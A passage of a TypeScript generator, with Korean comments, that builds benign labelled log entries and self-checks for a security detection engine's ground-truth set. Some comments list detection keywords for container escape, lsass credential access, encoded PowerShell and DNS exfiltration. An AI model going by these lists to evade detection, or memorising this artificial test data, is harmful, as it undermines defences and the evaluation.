    const ua = isProbe ? probeUas[i % probeUas.length] : BENIGN_UAS[i % BENIGN_UAS.length];
    const day = 9 + (i % 10);
    const hour = 12 + (i % 8);
    const request = `GET ${path} HTTP/1.1`;
    rows.push([ip, day, hour, request, status, size, 0]);
    if (i < 12) {
      rows.push([ip, day, hour, request, status, size, (i % 4) + 4]);
    }
  }
  void hosts;
  return benignClfFamily('ben-healthx', '헬스체크/정적 리소스 — BENIGN 판정(쿼리스트링 없음)', rows.slice(0, 24));
}

function buildWebx(): DraftEntry[] {
  // 일반 웹 트래픽 — 파라미터는 있으나 공격 문자열 없음 → BENIGN.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['198.51.100.81', 10, 1, 'GET /product/4812 HTTP/1.1', 200, 1540, 0],
    ['198.51.100.81', 10, 1, 'GET /cart HTTP/1.1', 200, 890, 0],
    ['203.0.113.111', 10, 2, 'POST /api/v1/orders HTTP/1.1', 201, 1120, 1],
    ['203.0.113.111', 10, 2, 'GET /orders?page=2 HTTP/1.1', 200, 4210, 1],
    ['192.0.2.101', 10, 3, 'GET /search?q=laptop+case HTTP/1.1', 200, 2330, 2],
    ['192.0.2.101', 10, 3, 'GET /search?q=wireless+mouse HTTP/1.1', 200, 2140, 2],
    ['198.51.100.82', 10, 9, 'GET /api/users/me/profile HTTP/1.1', 200, 640, 3],
    ['198.51.100.82', 10, 9, 'PUT /api/users/me/profile HTTP/1.1', 200, 320, 3],
    ['203.0.113.112', 11, 10, 'GET /blog/2026/zero-detect HTTP/1.1', 200, 5480, 4],
    ['203.0.113.112', 11, 10, 'GET /blog/feed.xml HTTP/1.1', 200, 12040, 4],
    ['192.0.2.102', 11, 11, 'GET /images/gallery/hero.jpg HTTP/1.1', 200, 88420, 5],
    ['192.0.2.102', 11, 11, 'GET /images/gallery/thumb-1.jpg HTTP/1.1', 200, 12400, 5],
    ['198.51.100.83', 11, 12, 'POST /api/v1/feedback HTTP/1.1', 202, 460, 6],
    ['198.51.100.83', 11, 12, 'GET /api/v1/feedback?status=open HTTP/1.1', 200, 980, 6],
    ['203.0.113.113', 11, 14, 'GET /pricing HTTP/1.1', 200, 3120, 7],
    ['203.0.113.113', 11, 14, 'GET /pricing?plan=team HTTP/1.1', 200, 3140, 7],
    ['192.0.2.103', 12, 15, 'GET /docs/getting-started HTTP/1.1', 200, 7420, 0],
    ['192.0.2.103', 12, 15, 'GET /docs/api/reference HTTP/1.1', 200, 15230, 0],
    ['198.51.100.84', 12, 16, 'PATCH /api/inventory/9921 HTTP/1.1', 200, 280, 1],
    ['198.51.100.84', 12, 16, 'DELETE /api/cart/items/551 HTTP/1.1', 204, 0, 1],
    ['203.0.113.114', 12, 17, 'GET /checkout/shipping HTTP/1.1', 200, 2210, 2],
    ['203.0.113.114', 12, 17, 'POST /checkout/pay HTTP/1.1', 200, 1640, 2],
    ['192.0.2.104', 13, 18, 'GET /sitemap.xml HTTP/1.1', 200, 34210, 3],
    ['192.0.2.104', 13, 18, 'GET /robots.txt HTTP/1.1', 200, 210, 3],
    ['198.51.100.85', 13, 19, 'GET /compare?a=4812&b=4813 HTTP/1.1', 200, 4210, 4],
    ['198.51.100.85', 13, 19, 'POST /api/reviews HTTP/1.1', 201, 540, 4],
    ['203.0.113.115', 13, 20, 'GET /news/2026/12/release-notes HTTP/1.1', 200, 6120, 5],
    ['203.0.113.115', 13, 20, 'GET /news RSS 1.0 HTTP/1.1', 301, 0, 5],
    ['192.0.2.105', 14, 8, 'GET /account/security HTTP/1.1', 200, 2980, 6],
    ['192.0.2.105', 14, 8, 'POST /account/security/sessions/revoke HTTP/1.1', 200, 120, 6],
    ['198.51.100.86', 14, 9, 'GET /shipping/track?order=88231 HTTP/1.1', 200, 1980, 7],
    ['198.51.100.86', 14, 9, 'GET /shipping/rates?country=KR HTTP/1.1', 200, 860, 7],
    ['203.0.113.116', 14, 10, 'GET /returns/policy HTTP/1.1', 200, 2410, 0],
    ['203.0.113.116', 14, 10, 'POST /returns/request HTTP/1.1', 201, 720, 0],
    ['192.0.2.106', 15, 11, 'GET /gift-cards/balance HTTP/1.1', 200, 440, 1],
    ['192.0.2.106', 15, 11, 'GET /gift-cards/purchase?amount=50000 HTTP/1.1', 200, 1120, 1],
    ['198.51.100.87', 15, 12, 'GET /store/locator?city=Seoul HTTP/1.1', 200, 3240, 2],
    ['198.51.100.87', 15, 12, 'GET /store/4412/hours HTTP/1.1', 200, 680, 2],
    ['203.0.113.117', 15, 13, 'PUT /api/push-tokens HTTP/1.1', 200, 260, 3],
    ['203.0.113.117', 15, 13, 'GET /api/push-tokens?platform=ios HTTP/1.1', 200, 540, 3],
    ['192.0.2.107', 16, 14, 'GET /legal/terms HTTP/1.1', 200, 8210, 4],
    ['192.0.2.107', 16, 14, 'GET /legal/privacy HTTP/1.1', 200, 9440, 4],
    ['198.51.100.88', 16, 15, 'GET /catalog?category=audio&sort=price HTTP/1.1', 200, 6420, 5],
    ['198.51.100.88', 16, 15, 'GET /catalog/brands?page=3 HTTP/1.1', 200, 3180, 5],
  ];
  return benignClfFamily('ben-webx', '일반 웹 트래픽 — BENIGN 판정', rows);
}

function buildLoginx(): DraftEntry[] {
  // 로그인 성공/실패 — "failed password" 등 금지 문구 없는 정상 인증 흐름.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['198.51.100.90', 16, 9, 'POST /login HTTP/1.1', 200, 420, 0],
    ['198.51.100.90', 16, 9, 'GET /dashboard HTTP/1.1', 200, 3210, 0],
    ['203.0.113.120', 16, 9, 'POST /login HTTP/1.1', 401, 180, 1],
    ['203.0.113.120', 16, 9, 'POST /login HTTP/1.1', 200, 430, 1],
    ['192.0.2.110', 16, 10, 'POST /login HTTP/1.1', 200, 410, 2],
    ['192.0.2.110', 16, 10, 'GET /logout HTTP/1.1', 302, 0, 2],
    ['198.51.100.91', 17, 11, 'POST /api/auth/session HTTP/1.1', 201, 620, 3],
    ['198.51.100.91', 17, 11, 'DELETE /api/auth/session HTTP/1.1', 204, 0, 3],
    ['203.0.113.121', 17, 12, 'POST /login HTTP/1.1', 429, 240, 4],
    ['203.0.113.121', 17, 12, 'GET /login?retry=1 HTTP/1.1', 200, 980, 4],
    ['192.0.2.111', 17, 13, 'POST /login HTTP/1.1', 200, 405, 5],
    ['192.0.2.111', 17, 13, 'GET /api/me HTTP/1.1', 200, 560, 5],
    ['198.51.100.92', 18, 14, 'POST /password/reset/request HTTP/1.1', 200, 320, 6],
    ['198.51.100.92', 18, 14, 'POST /password/reset/confirm HTTP/1.1', 200, 280, 6],
    ['203.0.113.122', 18, 15, 'POST /mfa/verify HTTP/1.1', 200, 360, 7],
    ['203.0.113.122', 18, 15, 'GET /mfa/recovery-codes HTTP/1.1', 200, 1240, 7],
  ];
  return benignClfFamily('ben-loginx', '정상 로그인/인증 흐름 — BENIGN 판정', rows);
}

function buildDbx(): DraftEntry[] {
  // DB 정상 쿼리 — 공격 테이블/키워드 없는 일반 조회.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.1.10', 18, 9, 'db-audit: SELECT order_id, total FROM orders WHERE status=\'paid\' duration=42ms', 200, 0, 0],
    ['10.0.1.10', 18, 9, 'db-audit: SELECT sku, stock FROM inventory WHERE warehouse=ICN duration=18ms', 200, 0, 0],
    ['10.0.1.11', 18, 10, 'db-audit: UPDATE carts SET updated_at=NOW() WHERE cart_id=551 duration=9ms', 200, 0, 1],
    ['10.0.1.11', 18, 10, 'db-audit: INSERT INTO audit_log (actor, action) VALUES (\'svc\', \'sync\') duration=6ms', 200, 0, 1],
    ['10.0.1.12', 18, 11, 'db-audit: SELECT id, name FROM products LIMIT 100 duration=25ms', 200, 0, 2],
    ['10.0.1.12', 18, 11, 'db-audit: SELECT COUNT(*) FROM sessions WHERE active=true duration=11ms', 200, 0, 2],
    ['10.0.1.13', 19, 12, 'db-audit: BEGIN; DELETE FROM tmp_imports; COMMIT; duration=14ms', 200, 0, 3],
    ['10.0.1.13', 19, 12, 'db-audit: ANALYZE orders duration=240ms', 200, 0, 3],
    ['10.0.1.14', 19, 13, 'db-audit: SELECT region, SUM(total) FROM orders GROUP BY region duration=88ms', 200, 0, 4],
    ['10.0.1.14', 19, 13, 'db-audit: CREATE INDEX idx_orders_status ON orders (status) duration=820ms', 200, 0, 4],
    ['10.0.1.15', 19, 14, 'db-audit: SELECT * FROM settings WHERE key=\'ui.theme\' duration=4ms', 200, 0, 5],
    ['10.0.1.15', 19, 14, 'db-audit: UPDATE settings SET value=\'dark\' WHERE key=\'ui.theme\' duration=5ms', 200, 0, 5],
    ['10.0.1.16', 20, 15, 'db-audit: SELECT job_id, state FROM jobs WHERE state=\'pending\' duration=21ms', 200, 0, 6],
    ['10.0.1.16', 20, 15, 'db-audit: DELETE FROM jobs WHERE state=\'done\' AND finished_at < NOW() - INTERVAL \'7 days\' duration=35ms', 200, 0, 6],
    ['10.0.1.17', 20, 16, 'db-audit: VACUUM audit_log duration=410ms', 200, 0, 7],
    ['10.0.1.17', 20, 16, 'db-audit: CHECKPOINT duration=120ms', 200, 0, 7],
  ];
  return rows.map(([ip, day, hour, req], i) =>
    makeBenign(`ben-dbx-${String(i + 1).padStart(2, '0')}`, 'syslog', req, '정상 DB 쿼리 — BENIGN 판정')
  );
}

function buildK8sx(): DraftEntry[] {
  // K8s 정상 운영 로그 — exec/privileged/nsenter 금지 문자 없는 이벤트.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.2.10', 20, 9, 'k8s-audit: api-server pod api-7d9f created namespace=prod user=system:serviceaccount:ci:deployer', 200, 0, 0],
    ['10.0.2.10', 20, 9, 'k8s-audit: kubelet container started image=registry.acme.local/api:1.42.0 pod=web-6c8b', 200, 0, 0],
    ['10.0.2.11', 20, 10, 'k8s-audit: deployment rollout complete namespace=prod revision=118', 200, 0, 1],
    ['10.0.2.11', 20, 10, 'k8s-audit: hpa scaled web deployment 4->6 replicas namespace=prod', 200, 0, 1],
    ['10.0.2.12', 20, 11, 'k8s-audit: pod scheduled node=worker-3 pod=cache-9a12 namespace=data', 200, 0, 2],
    ['10.0.2.12', 20, 11, 'k8s-audit: pod evicted reason=NodeUnderPressure pod=legacy-4b10', 200, 0, 2],
    ['10.0.2.13', 21, 12, 'k8s-audit: networkpolicy created name=deny-ingress-external namespace=prod', 200, 0, 3],
    ['10.0.2.13', 21, 12, 'k8s-audit: ingress updated host=app.acme.local namespace=prod', 200, 0, 3],
    ['10.0.2.14', 21, 13, 'k8s-audit: configmap updated name=app-config namespace=prod version=88', 200, 0, 4],
    ['10.0.2.14', 21, 13, 'k8s-audit: secret rotated name=db-credentials namespace=prod rotation=automatic', 200, 0, 4],
    ['10.0.2.15', 21, 14, 'k8s-audit: cronjob run finished job=nightly-report schedule=0 2 * * *', 200, 0, 5],
    ['10.0.2.15', 21, 14, 'k8s-audit: pod completed successfully job=nightly-report-2841', 200, 0, 5],
    ['10.0.2.16', 22, 15, 'k8s-audit: node ready worker-5 status=Ready kubelet=v1.29.2', 200, 0, 6],
    ['10.0.2.16', 22, 15, 'k8s-audit: pvc bound claim=data-pvc namespace=data volume=local-path', 200, 0, 6],
  ];
  return rows.map(([_ip, _day, _hour, raw], i) =>
    makeBenign(`ben-k8sx-${String(i + 1).padStart(2, '0')}`, 'syslog', raw, 'K8s 정상 운영 이벤트 — BENIGN 판정')
  );
}

function buildCloudx(): DraftEntry[] {
  // 클라우드 정상 API — AssumeRole/GetSecretValue/ListBuckets/GetObject+prod-customer 금지.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.3.10', 22, 9, 'cloudtrail: CreateUser user=dev-01 identity=console source=203.0.113.130', 200, 0, 0],
    ['10.0.3.10', 22, 9, 'cloudtrail: AttachRolePolicy policy=ReadOnlyAccess role=analyst', 200, 0, 0],
    ['10.0.3.11', 22, 10, 'cloudtrail: PutBucketPolicy bucket=static-assets-acme policy-version=2026-12', 200, 0, 1],
    ['10.0.3.11', 22, 10, 'cloudtrail: CreateFunction function=thumbnailer runtime=nodejs20', 200, 0, 1],
    ['10.0.3.12', 22, 11, 'cloudtrail: UpdateFunctionCode function=thumbnailer version=$LATEST sha=ab12', 200, 0, 2],
    ['10.0.3.12', 22, 11, 'cloudtrail: Invoke function=thumbnailer request=abc-123 duration=840ms', 200, 0, 2],
    ['10.0.3.13', 23, 12, 'cloudtrail: CreateQueue queue=job-results visibility=30', 200, 0, 3],
    ['10.0.3.13', 23, 12, 'cloudtrail: SendMessage queue=job-results message-id=def-456', 200, 0, 3],
    ['10.0.3.14', 23, 13, 'cloudtrail: DescribeInstances instance=i-0a1b2c3 filter=tag:env=prod', 200, 0, 4],
    ['10.0.3.14', 23, 13, 'cloudtrail: ModifySecurityGroupRules group=sg-web-01 action=ingress', 200, 0, 4],
    ['10.0.3.15', 23, 14, 'cloudtrail: CreateDBSnapshot db-instance=analytics-retail snapshot-id=snap-77', 200, 0, 5],
    ['10.0.3.15', 23, 14, 'cloudtrail: RestoreDBClusterFromSnapshot cluster=reporting source=snap-77', 200, 0, 5],
    ['10.0.3.16', 24, 15, 'cloudtrail: PublishTopicMessage topic=alerting subject=disk-usage message-id=ghi-789', 200, 0, 6],
    ['10.0.3.16', 24, 15, 'cloudtrail: Subscribe topic=alerting protocol=email endpoint=soc-team', 200, 0, 6],
  ];
  return rows.map(([_ip, _day, _hour, raw], i) =>
    makeBenign(`ben-cloudx-${String(i + 1).padStart(2, '0')}`, 'syslog', raw, '클라우드 정상 API 이벤트 — BENIGN 판정')
  );
}

function buildNetx(): DraftEntry[] {
  // 네트워크 정상 트래픽 — NXDOMAIN/TXT장문/bytes_out임계/UDP53 금지.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.4.10', 24, 9, 'firewall: rule=allow src=10.0.4.20 dst=203.0.113.140 dst_port=443 proto=TCP action=accept', 200, 0, 0],
    ['10.0.4.10', 24, 9, 'firewall: rule=allow src=10.0.4.21 dst=198.51.100.95 dst_port=80 proto=TCP action=accept', 200, 0, 0],
    ['10.0.4.11', 24, 10, 'dns: query A www.acme.com type A rcode=0 answer=203.0.113.200', 200, 0, 1],
    ['10.0.4.11', 24, 10, 'dns: query A api.acme.com type A rcode=0 answer=198.51.100.200', 200, 0, 1],
    ['10.0.4.12', 24, 11, 'netflow: flow src=10.0.4.30 dst=203.0.113.150 proto=TCP dport=443 packets=120 bytes_out=102400', 200, 0, 2],
    ['10.0.4.12', 24, 11, 'netflow: flow src=10.0.4.31 dst=198.51.100.150 proto=TCP dport=8443 packets=80 bytes_out=64000', 200, 0, 2],
    ['10.0.4.13', 25, 12, 'vpn: gateway=vpn-01 user=jkim tunnel=ikev2 status=established', 200, 0, 3],
    ['10.0.4.13', 25, 12, 'vpn: gateway=vpn-02 user=smoon tunnel=ikev2 status=teardown', 200, 0, 3],
    ['10.0.4.14', 25, 13, 'proxy: cache hit url=cdn.acme.com/app.js ratio=0.92', 200, 0, 4],
    ['10.0.4.14', 25, 13, 'proxy: cache refresh url=cdn.acme.com/styles.css ratio=0.0', 200, 0, 4],
    ['10.0.4.15', 25, 14, 'smtp: relay=mail-01 from=svc-acme to=partner-org result=queued', 200, 0, 5],
    ['10.0.4.15', 25, 14, 'smtp: queue flush relay=mail-02 messages=14 delivered=14', 200, 0, 5],
    ['10.0.4.16', 26, 15, 'ntp: server=time-01 offset=+0.002s stratum=2 synchronized=true', 200, 0, 6],
    ['10.0.4.16', 26, 15, 'snmp: poll switch-01 if_inOctets=482913 if_outOctets=921045', 200, 0, 6],
    ['10.0.4.17', 26, 16, 'ldap: bind user=svc-sync base=dc=acme,dc=local result=success duration=12ms', 200, 0, 7],
    ['10.0.4.17', 26, 16, 'ldap: search group=security-auditors scope=subtree result=12 entries', 200, 0, 7],
    ['10.0.4.18', 26, 17, 'radius: nas=ap-floor2 user=visitor-01 status=Accept session=42s', 200, 0, 0],
  ];
  return rows.map(([_ip, _day, _hour, raw], i) =>
    makeBenign(`ben-netx-${String(i + 1).padStart(2, '0')}`, 'syslog', raw, '정상 네트워크 트래픽 — BENIGN 판정')
  );
}

function buildWinx(): DraftEntry[] {
  // Windows 정상 이벤트 — 4688/4625/lsass/powershell -enc 금지.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.5.10', 26, 9, 'win-dc2: EventID=4624 Account: jkim Logon Type: 3 Workstation: FS-01', 200, 0, 0],
    ['10.0.5.10', 26, 9, 'win-dc2: EventID=4634 Session closed user=jkim session=0x1F', 200, 0, 0],
    ['10.0.5.11', 26, 10, 'win-app2: EventID=4728 Member added to security group security-auditors', 200, 0, 1],
    ['10.0.5.11', 26, 10, 'win-app2: EventID=4729 Member removed from security group legacy-users', 200, 0, 1],
    ['10.0.5.12', 27, 11, 'win-ws3: EventID=7040 Service change auto-start start-type', 200, 0, 2],
    ['10.0.5.12', 27, 11, 'win-ws3: EventID=7036 Service state running stopped', 200, 0, 2],
    ['10.0.5.13', 27, 12, 'win-db2: EventID=1102 audit log cleared by administrator', 200, 0, 3],
    ['10.0.5.13', 27, 12, 'win-db2: EventID=4719 audit policy changed by administrator', 200, 0, 3],
    ['10.0.5.14', 27, 13, 'win-app3: EventID=4648 explicit credential logon from backup-01', 200, 0, 4],
    ['10.0.5.14', 27, 13, 'win-app3: EventID=4670 permissions object changed', 200, 0, 4],
    ['10.0.5.15', 28, 14, 'win-ws4: EventID=4657 registry value modified HKLM\\Software\\Policies', 200, 0, 5],
    ['10.0.5.15', 28, 14, 'win-ws4: EventID=4907 firewall rule changed by administrator', 200, 0, 5],
  ];
  return rows.map(([_ip, _day, _hour, raw], i) =>
    makeBenign(`ben-winx-${String(i + 1).padStart(2, '0')}`, 'syslog', raw, 'Windows 정상 이벤트 — BENIGN 판정')
  );
}

function buildSysx(): DraftEntry[] {
  // 리눅스/서비스 정상 syslog — 공격 문자열 전부 배제.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.6.10', 28, 9, '<13>Dec 28 09:00:01 web-01 systemd[1]: Started nginx.service', 200, 0, 0],
    ['10.0.6.10', 28, 9, '<13>Dec 28 09:00:01 web-01 systemd[1]: Reloading nginx.service', 200, 0, 0],
    ['10.0.6.11', 28, 10, '<13>Dec 28 10:00:00 app-01 cron[441]: (root) CMD (/opt/scripts/rotate.sh)', 200, 0, 1],
    ['10.0.6.11', 28, 10, '<13>Dec 28 10:05:00 app-01 cron[442]: (root) CMD (logrotate /etc/logrotate.conf)', 200, 0, 1],
    ['10.0.6.12', 28, 11, '<13>Dec 28 11:12:00 db-01 kernel: [UFS] task jbd2/sda1-8:2451 blocks flushed', 200, 0, 2],
    ['10.0.6.12', 28, 11, '<13>Dec 28 11:20:00 db-01 kernel: EXT4-fs (sdb1): mounted filesystem ro', 200, 0, 2],
    ['10.0.6.13', 28, 12, '<13>Dec 28 12:00:00 cache-01 redis-server[881]: Ready to accept connections tcp', 200, 0, 3],
    ['10.0.6.13', 28, 12, '<13>Dec 28 12:30:00 cache-01 redis-server[881]: Background saving done 1 keys', 200, 0, 3],
    ['10.0.6.14', 29, 9, '<13>Dec 29 09:00:00 mon-01 prometheus[901]: TSDB head compaction took 4s', 200, 0, 4],
    ['10.0.6.14', 29, 9, '<13>Dec 29 09:05:00 mon-01 alertmanager[902]: notification sent alert=DiskUsage', 200, 0, 4],
    ['10.0.6.15', 29, 10, '<13>Dec 29 10:00:00 ci-01 jenkins[1201]: build #842 finished SUCCESS', 200, 0, 5],
    ['10.0.6.15', 29, 10, '<13>Dec 29 10:10:00 ci-01 jenkins[1202]: build #843 started on agent-2', 200, 0, 5],
    ['10.0.6.16', 29, 11, '<13>Dec 29 11:00:00 k8s-node-1 kubelet[501]: Pod sync loop completed in 120ms', 200, 0, 6],
    ['10.0.6.16', 29, 11, '<13>Dec 29 11:30:00 k8s-node-1 containerd[520]: sandbox created id=8842', 200, 0, 6],
    ['10.0.6.17', 29, 12, '<13>Dec 29 12:00:00 auth-01 sshd[701]: Accepted publickey for jkim from 198.51.100.110 port 51010', 200, 0, 7],
    ['10.0.6.17', 29, 12, '<13>Dec 29 12:00:05 auth-01 sshd[701]: Received disconnect from 198.51.100.110 port 51010', 200, 0, 7],
    ['10.0.6.18', 29, 13, '<13>Dec 29 13:00:00 mail-01 postfix/smtp[880]: to=<partner-org> relay=mx1.example.net', 200, 0, 0],
    ['10.0.6.18', 29, 13, '<13>Dec 29 13:00:02 mail-01 postfix/qmgr[879]: queued message-id=4A21', 200, 0, 0],
    ['10.0.6.19', 29, 14, '<13>Dec 29 14:00:00 log-01 rsyslogd[301]: imuxsock: received 1204 messages', 200, 0, 1],
    ['10.0.6.19', 29, 14, '<13>Dec 29 14:30:00 log-01 logrotate[302]: rotating /var/log/app/*.log', 200, 0, 1],
    ['10.0.6.20', 29, 15, '<13>Dec 29 15:00:00 nas-01 smartd[601]: Device /dev/sda: PASSING', 200, 0, 2],
    ['10.0.6.20', 29, 15, '<13>Dec 29 15:30:00 ups-01 nut-server[610]: battery charged, load 22%', 200, 0, 2],
  ];
  return rows.map(([ip, day, hour, raw, status, size, ua], i) =>
    makeBenign(`ben-sysx-${String(i + 1).padStart(2, '0')}`, 'syslog', raw, '정상 시스템 syslog — BENIGN 판정')
  ).slice(0, 22);
}

function buildAppx(): DraftEntry[] {
  // 애플리케이션 정상 로그 — 공격 문자열 배제.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.7.10', 29, 16, 'app01: task=export user=analyst-01 format=csv rows=4200 duration=8s', 200, 0, 0],
    ['10.0.7.10', 29, 16, 'app01: task=report schedule=weekly status=done', 200, 0, 0],
    ['10.0.7.11', 29, 17, 'app02: scheduler tick interval=60s jobs_active=3', 200, 0, 1],
    ['10.0.7.11', 29, 17, 'app02: worker pool resized 4->6 workers=6', 200, 0, 1],
    ['10.0.7.12', 30, 9, 'app03: migration applied version=20261228.3 checksum=ok', 200, 0, 2],
    ['10.0.7.12', 30, 9, 'app03: seed data loaded env=staging records=180', 200, 0, 2],
    ['10.0.7.13', 30, 10, 'app04: webhook delivered url=https://partner.example.org/hook status=200', 200, 0, 3],
    ['10.0.7.13', 30, 10, 'app04: webhook retry queued event=order.created attempt=2', 200, 0, 3],
    ['10.0.7.14', 30, 11, 'app05: cache warmed keys=12400 hit_ratio=0.97', 200, 0, 4],
    ['10.0.7.14', 30, 11, 'app05: rate limiter configured limit=1200 window=60s', 200, 0, 4],
    ['10.0.7.15', 30, 12, 'app06: feature flag evaluated checkout-v2=enabled user=beta-01', 200, 0, 5],
    ['10.0.7.15', 30, 12, 'app06: rollout percentage adjusted 25->50', 200, 0, 5],
    ['10.0.7.16', 30, 13, 'app07: search index rebuild completed docs=2100000 duration=94s', 200, 0, 6],
    ['10.0.7.16', 30, 13, 'app07: index optimization merged segments=128', 200, 0, 6],
    ['10.0.7.17', 31, 9, 'app08: audit export created scope=quarter-4 format=pdf', 200, 0, 7],
    ['10.0.7.17', 31, 9, 'app08: retention policy applied purge_after=2027-01-01', 200, 0, 7],
  ];
  return rows.map(([_ip, _day, _hour, raw], i) =>
    makeBenign(`ben-appx-${String(i + 1).padStart(2, '0')}`, 'syslog', raw, '정상 애플리케이션 로그 — BENIGN 판정')
  );
}

// __FAMILIES__

// ---------------------------------------------------------------------------
// 자기검증 + 병합 + 출력
// ---------------------------------------------------------------------------

function verifyGenerated(entry: DraftEntry): void {
  const prediction = predictResolution(entry.rawLog);

  if (!prediction.strictMaskOk) {
    throw new Error(
      `${entry.id}: maskPIIStrict 실패 — 원문에 PII/시크릿 필드가 남아 있습니다(설계 위반). ` +
        `llmEligible=false로 평가되어 의도와 다른 경로로 측정될 수 있습니다.`
    );
  }

  if (entry.label === 'attack') {
    if (BENIGN_RESOLUTIONS.has(prediction.attackId)) {
      throw new Error(
        `${entry.id}: 공격 엔트리인데 엔진 예측이 ${prediction.attackId || '(빈 문자열=BENIGN)'} — 미탐(FN)됩니다. ` +
          `의도: ${entry.intent}`
      );
    }
    if (prediction.attackId !== entry.expectedAttackId) {
      throw new Error(
        `${entry.id}: 의도 ${entry.expectedAttackId} ≠ 엔진 예측 ${prediction.attackId} ` +
          `(sigma=${prediction.sigmaRuleId ?? 'none'}, heuristic=${prediction.heuristicIndex ?? 'none'}) — 의도: ${entry.intent}`
      );
    }
    const expectSigma = entry.sigmaRuleId ?? null;
    if (prediction.sigmaRuleId !== expectSigma) {
      throw new Error(
        `${entry.id}: sigmaRuleId 메타데이터 불일치 — 선언 ${expectSigma ?? 'none'} ≠ 예측 ${prediction.sigmaRuleId ?? 'none'}`
      );
    }
  } else {
    if (!BENIGN_RESOLUTIONS.has(prediction.attackId)) {
      throw new Error(
        `${entry.id}: 정상 엔트리인데 엔진이 ${prediction.attackId}로 분류합니다(오탐 FP). ` +
          `원문: ${entry.rawLog}`
      );
    }
  }
}

function verifyExisting(entry: GroundTruthEntry): void {
  const prediction = predictResolution(entry.rawLog);
  if (!prediction.strictMaskOk) {
    throw new Error(`${entry.id}: 기존 시드도 maskPIIStrict 실패 — 시드 정합성 확인 필요`);
  }
  if (entry.label === 'attack') {
    if (!entry.acceptableAttackIds.includes(prediction.attackId)) {
      throw new Error(
        `${entry.id}: 기존 시드 어긋남 — 기대 ${entry.expectedAttackId}(${entry.acceptableAttackIds.join('/')}) ≠ 예측 ${prediction.attackId}`
      );
    }
  } else if (!BENIGN_RESOLUTIONS.has(prediction.attackId)) {
    throw new Error(`${entry.id}: 기존 시드 benign인데 엔진이 ${prediction.attackId}로 분류합니다`);
  }
}

function main(): void {
  // 1) 기존 파일(시드) 로드 — 순서 보존
  const existingContent = readFileSync(OUT_PATH, 'utf8');
  const seedEntries: GroundTruthEntry[] = [];
  existingContent
    .split('\n')
    .map((line) => line.trim())
    .filter(Boolean)
    .forEach((line, index) => {
      seedEntries.push(parseExistingLine(line, index + 1));
    });
  if (seedEntries.length === 0) throw new Error('기존 정답셋이 비어 있습니다');

  // 2) 기존 id 집합 — 중복 id는 첫 등장 우선(시드 수정 없음)
  const existingIds = new Set(seedEntries.map((e) => e.id));

  // 3) 패밀리 생성
  const generated: DraftEntry[] = [...buildAllFamilies()];

  // 4) 생성 엔트리 자기검증(전부 통과해야만 출력)
  for (const entry of generated) {
    verifyGenerated(entry);
  }

  // 5) 시드 재검증(엔진과 어긋난 시드가 있으면 함께 보고)
  for (const entry of seedEntries) {
    verifyExisting(entry);
  }

  // 6) 병합 — 시드 순서 유지, 그 뒤에 신규 엔트리를 패밀리 순서대로 추가
  const merged: GroundTruthEntry[] = [...seedEntries];
  let appended = 0;
  let skipped = 0;
  for (const entry of generated) {
    if (existingIds.has(entry.id)) {
      skipped += 1;
      continue;
    }
    existingIds.add(entry.id);
    merged.push({
      id: entry.id,
      format: entry.format,
      rawLog: entry.rawLog,
      label: entry.label,
      expectedAttackId: entry.expectedAttackId,
      acceptableAttackIds: entry.acceptableAttackIds,
      ...(entry.sigmaRuleId !== undefined ? { sigmaRuleId: entry.sigmaRuleId } : {}),
      ...(entry.note !== undefined ? { note: entry.note } : {}),
    });
    appended += 1;
  }

  // 7) rawLog 전역 중복 검증(평가 하네스는 id만 검사하지만, 동일 원문은 측정 중복을 유발)
  const rawLogSeen = new Map<string, string>();
  const dupProblems: string[] = [];
  for (const entry of merged) {
    const key = `${entry.format}|${entry.rawLog}`;
    const prev = rawLogSeen.get(key);
    if (prev !== undefined) {
      dupProblems.push(`${entry.id} ↔ ${prev} (${key.slice(0, 80)}...)`);
    } else {
      rawLogSeen.set(key, entry.id);
    }
  }
  if (dupProblems.length > 0) {
    throw new Error(`원문 중복 ${dupProblems.length}건:\n  ${dupProblems.join('\n  ')}`);
  }

  // 8) 직렬화 — 필드 순서 고정(멱등 출력 보장), 원자적 쓰기
  const serialized = merged.map((entry) => {
    const obj: Record<string, unknown> = {
      id: entry.id,
      format: entry.format,
      rawLog: entry.rawLog,
      label: entry.label,
      expectedAttackId: entry.expectedAttackId,
      acceptableAttackIds: entry.acceptableAttackIds,
    };
    if (entry.sigmaRuleId !== undefined) obj.sigmaRuleId = entry.sigmaRuleId;
    if (entry.note !== undefined) obj.note = entry.note;
    return JSON.stringify(obj);
  });
  const output = `${serialized.join('\n')}\n`;

  const tmpPath = `${OUT_PATH}.tmp`;
  writeFileSync(tmpPath, output, 'utf8');
  try {
    renameSync(tmpPath, OUT_PATH);
  } catch (err) {
    unlinkSync(tmpPath);
    throw err;
  }

  // 9) 요약 보고
  const attacks = merged.filter((e) => e.label === 'attack').length;
  const benign = merged.filter((e) => e.label === 'benign').length;
  const sigmaMatched = merged.filter((e) => e.sigmaRuleId !== undefined).length;
  console.log(`[gt:generate] 완료 — ${OUT_PATH}`);
  console.log(`  시드 ${seedEntries.length}건 유지 + 신규 ${appended}건 추가(중복 스킵 ${skipped}건) = 총 ${merged.length}건`);
  console.log(`  공격 ${attacks}건 / 정상 ${benign}건 (각 200건 이상 목표 달성: ${attacks >= 200 && benign >= 200 ? '예' : '아니오'})`);
  console.log(`  Sigma 매칭 메타데이터 보유 ${sigmaMatched}건, 휴리스틱/기타 ${merged.length - sigmaMatched}건`);
}

function buildAllFamilies(): DraftEntry[] {
  return [
    ...buildWaf001x(),
    ...buildWaf002x(),
    ...buildLin003x(),
    ...buildK8s004x(),
    ...buildCld005x(),
    ...buildNgx006x(),
    ...buildFw007x(),
    ...buildNet008x(),
    ...buildDb009x(),
    ...buildWin010x(),
    ...buildSiem011x(),
    ...buildXss(),
    ...buildSsrf(),
    ...buildCmdi(),
    ...buildBruteforce(),
    ...buildScan(),
    ...buildHealthx(),
    ...buildWebx(),
    ...buildLoginx(),
    ...buildDbx(),
    ...buildK8sx(),
    ...buildCloudx(),
    ...buildNetx(),
    ...buildWinx(),
